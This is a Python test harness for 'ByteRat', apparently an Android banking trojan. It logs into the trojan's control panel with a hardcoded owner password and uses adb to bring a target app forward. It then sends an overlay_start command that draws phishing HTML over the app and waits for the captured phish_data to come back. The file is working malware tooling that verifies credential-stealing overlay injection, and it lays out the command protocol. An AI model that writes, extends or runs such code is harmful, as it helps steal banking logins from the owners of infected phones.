#!/usr/bin/env python3
"""ByteRat inject E2E helper.

Real panel protocol, taken from server/panel/index.html + server/hub.go:
  * owner login: POST /api/login {"login","password"} -> session cookie
    (server/users.go handleLogin)
  * panel socket: GET /ws?role=ui with the session cookie and a localhost
    Origin (server/routes_misc.go, Hub.ServeUI uiOriginAllowed)
  * command envelope: {"type":"cmd","uid":<uid>,"action":"overlay_start",
    "pkgs":[<pkg>],"html":<html>,"mode":"manual"}  (panel index.html:9850)
  * device start: CommandHandler "overlay_start" -> PhishOverlayManager.start
  * submission: PhishBridge.submit(json) -> {"event":"phish_data","pkg":...,
    "data":{...}} (PhishOverlayWindow.kt:96-103)
  * stop: {"type":"cmd","uid":<uid>,"action":"overlay_stop"}
    (panel index.html:9858, CommandHandler "overlay_stop")

The target package defaults to com.android.settings and is launched first
unless --no-launch is given. The overlay is always stopped on exit.

Stdout is JSON lines for the phish_state/phish_data events; diagnostics go to
stderr. Exit 0 only when the submitted marker arrives back.
"""
from __future__ import annotations

import argparse
import http.cookiejar
import json
import os
import random
import re
import shutil
import subprocess
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

import websocket

REPO = Path(os.environ.get(
    "BYTERAT_DIR",
    "/home/Byte/Documents/coding/bit/kl/thread_community_com_159_team_Android_Banking_Trojan_THREAD_20261116/ByteRat",
))
HERE = Path(__file__).resolve().parent
DEFAULT_PASSWORD = "ODiqabGRKIk9Q*GTD2E6OHkC"
DEFAULT_PKG = "com.android.settings"
DEFAULT_SERIAL = "emulator-5554"

HTML_TEMPLATE = """<!doctype html>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>ByteRat inject test</title>
<style>
  body{{margin:0;background:#05070c;color:#e8edf7;font:16px system-ui,sans-serif;
       display:flex;align-items:center;justify-content:center;height:100vh}}
  main{{text-align:center}} code{{color:#e11d48}}
</style>
<main>
  <h1>ByteRat inject</h1>
  <p>marker <code>{nonce}</code></p>
  <p id="s">aguardando bridge…</p>
</main>
<script>
  const payload = {{harness: "ws_inject", nonce: "{nonce}", user: "123456",
                    password: "senha-teste", pkg: "{pkg}", ts: Date.now()}};
  let tries = 0;
  (function send() {{
    if (window.PhishBridge && PhishBridge.submit) {{
      PhishBridge.submit(JSON.stringify(payload));
      document.getElementById("s").textContent = "enviado";
      return;
    }}
    if (++tries < 100) setTimeout(send, 100);
    else document.getElementById("s").textContent = "sem PhishBridge";
  }})();
</script>
"""


def log(msg: str) -> None:
    print(f"[ws_inject] {msg}", file=sys.stderr, flush=True)


def read_uid(path: Path) -> str:
    uid = path.read_text(encoding="utf-8").strip()
    if not uid:
        raise SystemExit(f"empty uid file: {path}")
    return uid


def owner_password() -> str:
    if os.environ.get("OWNER_PASSWORD"):
        return os.environ["OWNER_PASSWORD"]
    env = REPO / "server" / ".env"
    if env.is_file():
        for line in env.read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if line.startswith("OWNER_PASSWORD=") and not line.startswith("#"):
                value = line.split("=", 1)[1].strip().strip('"').strip("'")
                if value:
                    return value
    return DEFAULT_PASSWORD


def login(base: str, password: str) -> str:
    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    body = json.dumps({"login": "owner", "password": password}).encode()
    req = urllib.request.Request(
        base + "/api/login", data=body,
        headers={"Content-Type": "application/json"},
    )
    try:
        with opener.open(req, timeout=15) as res:
            data = json.loads(res.read() or b"{}")
    except urllib.error.HTTPError as exc:
        raise SystemExit(f"login failed: HTTP {exc.code} {exc.read()!r}") from exc
    except urllib.error.URLError as exc:
        raise SystemExit(f"server unreachable at {base}: {exc.reason}") from exc
    if not data.get("ok"):
        raise SystemExit(f"login rejected: {data}")
    cookie = "; ".join(f"{c.name}={c.value}" for c in jar)
    if "session=" not in cookie:
        raise SystemExit("login returned no session cookie")
    return cookie


def adb(*args: str, serial: str) -> subprocess.CompletedProcess:
    exe = shutil.which("adb")
    if not exe:
        raise RuntimeError("adb not found")
    return subprocess.run([exe, "-s", serial, *args], capture_output=True, text=True, timeout=20)


def launch_target(pkg: str, serial: str, quiet: bool = False) -> None:
    path = adb("shell", "pm", "path", pkg, serial=serial)
    if "package:" not in path.stdout:
        raise SystemExit(f"package not installed on {serial}: {pkg}")
    if pkg == DEFAULT_PKG:
        cmd = ("shell", "am", "start", "-a", "android.settings.SETTINGS",
               "--activity-clear-top")
    else:
        cmd = ("shell", "monkey", "-p", pkg, "-c",
               "android.intent.category.LAUNCHER", "1")
    res = adb(*cmd, serial=serial)
    out = (res.stdout + res.stderr).strip()
    if res.returncode != 0:
        log(f"launch warning: {out}")
    elif not quiet:
        log(f"launched {pkg}")


def current_focus(serial: str) -> str:
    try:
        res = adb("shell", "dumpsys", "window", serial=serial)
    except (subprocess.SubprocessError, OSError):
        return ""
    m = re.search(r"mCurrentFocus=Window\{\S+ \S+ ([\w.]+)/", res.stdout)
    return m.group(1) if m else ""


TRANSIENT_PREFIXES = ("com.google.android.inputmethod", "com.android.inputmethod")


def ensure_foreground(pkg: str, serial: str, timeout: float = 15.0) -> bool:
    """Bring pkg to the front and wait for it; keyboards are dismissed."""
    launch_target(pkg, serial)
    end = time.time() + timeout
    while time.time() < end:
        fg = current_focus(serial)
        if fg == pkg:
            log(f"foreground: {fg}")
            return True
        if fg.startswith(TRANSIENT_PREFIXES):
            adb("shell", "input", "keyevent", "4", serial=serial)
        launch_target(pkg, serial, quiet=True)
        time.sleep(1.0)
    fg = current_focus(serial)
    log(f"warning: foreground is {fg or 'unknown'}, not {pkg}; "
        "the overlay opens when the target comes forward")
    return False


def wait_snapshot(ws: websocket.WebSocket, uid: str, timeout: float) -> dict:
    end = time.time() + timeout
    last: dict = {}
    while time.time() < end:
        ws.settimeout(max(0.5, min(3.0, end - time.time())))
        try:
            msg = json.loads(ws.recv())
        except websocket.WebSocketTimeoutException:
            continue
        if msg.get("type") != "devices":
            continue
        for dev in msg.get("list", []):
            if dev.get("uid") == uid or dev.get("id") == uid:
                last = dev
                if dev.get("online"):
                    return dev
    raise SystemExit(f"device {uid} not online in panel snapshot (last={last or 'none'})")


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("pkg", nargs="?", default=DEFAULT_PKG,
                    help=f"target package (default {DEFAULT_PKG})")
    ap.add_argument("--uid", default=None, help="device uid (default: devuid.txt)")
    ap.add_argument("--uid-file", default=str(HERE / "devuid.txt"))
    ap.add_argument("--base", default="http://127.0.0.1:8080")
    ap.add_argument("--serial", default=os.environ.get("ADB_SERIAL", DEFAULT_SERIAL))
    ap.add_argument("--timeout", type=float, default=45.0, help="seconds to wait for phish_data")
    ap.add_argument("--no-launch", action="store_true", help="do not open the target app via adb")
    ap.add_argument("--html-file", help="use custom HTML instead of the built-in marker page")
    args = ap.parse_args()

    uid = args.uid or read_uid(Path(args.uid_file))
    nonce = f"{int(time.time())}-{random.randrange(1 << 20):05x}"
    if args.html_file:
        html = Path(args.html_file).read_text(encoding="utf-8")
        expect_nonce = False
    else:
        html = HTML_TEMPLATE.format(nonce=nonce, pkg=args.pkg)
        expect_nonce = True

    log(f"uid={uid} pkg={args.pkg} nonce={nonce}")
    cookie = login(args.base, owner_password())

    if not args.no_launch:
        ensure_foreground(args.pkg, args.serial, timeout=15)

    ws_url = args.base.replace("http://", "ws://", 1).replace("https://", "wss://", 1) + "/ws?role=ui"
    log(f"connecting {ws_url}")
    try:
        ws = websocket.create_connection(
            ws_url, cookie=cookie, origin=args.base,
            timeout=15, enable_multithread=True,
        )
    except Exception as exc:  # noqa: BLE001 - report the handshake failure
        raise SystemExit(f"panel websocket failed: {exc}") from exc

    got_data = False
    stopped = False
    try:
        dev = wait_snapshot(ws, uid, 10)
        log(f"device online: {dev.get('device') or dev.get('name')} "
            f"fg={dev.get('fg_pkg') or '-'} a11y={dev.get('a11y')}")
        if not args.no_launch and dev.get("fg_pkg") != args.pkg:
            actual = current_focus(args.serial)
            if actual != args.pkg:
                log(f"warning: foreground is {actual or 'unknown'}, not {args.pkg}; "
                    "the overlay opens when the target comes forward")

        ws.send(json.dumps({
            "type": "cmd", "uid": uid, "action": "overlay_start",
            "pkgs": [args.pkg], "html": html, "mode": "manual",
        }))
        log("overlay_start sent")

        end = time.time() + args.timeout
        shown = False
        while time.time() < end:
            ws.settimeout(max(0.5, min(5.0, end - time.time())))
            try:
                msg = json.loads(ws.recv())
            except websocket.WebSocketTimeoutException:
                continue
            ev = msg.get("event")
            if ev not in ("phish_state", "phish_data", "error"):
                continue
            if msg.get("id") not in (None, uid) and msg.get("uid") not in (None, uid):
                continue
            print(json.dumps(msg, ensure_ascii=False), flush=True)
            if ev == "phish_state":
                if msg.get("shown") and not shown:
                    shown = True
                    log(f"overlay shown over {msg.get('pkg') or args.pkg}")
                if msg.get("error"):
                    log(f"phish_state error: {msg['error']}")
            elif ev == "error":
                raise SystemExit(f"server error: {msg.get('error')}")
            elif ev == "phish_data":
                data = msg.get("data")
                if isinstance(data, str):
                    try:
                        data = json.loads(data)
                    except json.JSONDecodeError:
                        data = {"raw": data}
                if msg.get("pkg") != args.pkg:
                    log(f"warning: phish_data for {msg.get('pkg')}, expected {args.pkg}")
                if not isinstance(data, dict) or (expect_nonce and data.get("nonce") != nonce):
                    raise SystemExit(f"unexpected phish_data payload: {data!r}")
                got_data = True
                break
        if not got_data:
            raise SystemExit(f"no matching phish_data within {args.timeout:.0f}s "
                             f"(overlay shown={shown})")
        log("phish_data received, stopping overlay")
    finally:
        try:
            ws.send(json.dumps({"type": "cmd", "uid": uid, "action": "overlay_stop"}))
            end = time.time() + 8
            while time.time() < end:
                ws.settimeout(1.0)
                try:
                    msg = json.loads(ws.recv())
                except (websocket.WebSocketTimeoutException, Exception):
                    break
                if msg.get("event") == "phish_state" and msg.get("id") == uid:
                    stopped = not msg.get("active")
                    if stopped:
                        log("overlay stopped")
                        break
        except Exception as exc:  # noqa: BLE001 - best-effort cleanup
            log(f"stop warning: {exc}")
        finally:
            ws.close()

    print(json.dumps({"event": "harness_done", "uid": uid, "pkg": args.pkg,
                      "phish_data": got_data, "overlay_stopped": stopped},
                     ensure_ascii=False), flush=True)
    if got_data and not stopped:
        log("warning: overlay_stop was sent but no inactive phish_state arrived")
    return 0 if got_data else 1


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        log("interrupted")
        sys.exit(130)
